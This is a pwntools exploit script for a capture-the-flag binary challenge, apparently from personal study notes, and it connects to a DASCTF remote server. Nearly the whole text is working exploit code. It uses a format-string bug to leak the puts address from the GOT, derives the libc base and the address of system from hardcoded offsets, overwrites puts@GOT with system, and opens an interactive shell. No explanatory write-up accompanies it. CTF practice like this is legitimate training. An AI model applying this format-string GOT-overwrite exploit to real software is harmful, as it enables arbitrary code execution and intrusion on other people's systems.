

![Pasted image 20260826162541.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260826162541.png>)



```python
from pwn import *
from LibcSearcher import *

# context.arch = 'i386'
context.arch='amd64'
context.os = 'linux'
context.log_level = 'debug'

p=process('./d')
e = ELF('./d')

p=remote("e345650387e8d464f2c5cea0.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="e345650387e8d464f2c5cea0.tcp-ctf2.dasctf.com")
def log_addr(name,addr):
    log.success(f"find {name} successfully!------>"+str(hex(addr)))

libc=ELF("./libc.so.6")
puts_got=e.got['puts']
payload=b"%9$s...."+p64(puts_got)
p.sendline(b"1")
p.recvuntil(b"What's it\n")
p.send(payload)
print(hexdump(payload))
p.recvuntil(b"Oh thanks,There is my gift:\n")
recv=p.recv(6)
print(recv)
puts_addr=u64(recv.ljust(8,b"\x00"))
log_addr("puts_addr",puts_addr)
libc_addr=puts_addr-0x084ed0#libc.symbols['puts']
log_addr("libc_addr",libc_addr)
system=libc_addr+0x054d60#libc.symbols['system']
log_addr("system_addr",system)
p.sendline(b"1")
payload=fmtstr_payload(8,{puts_got:system})
p.send(payload)

p.interactive()
```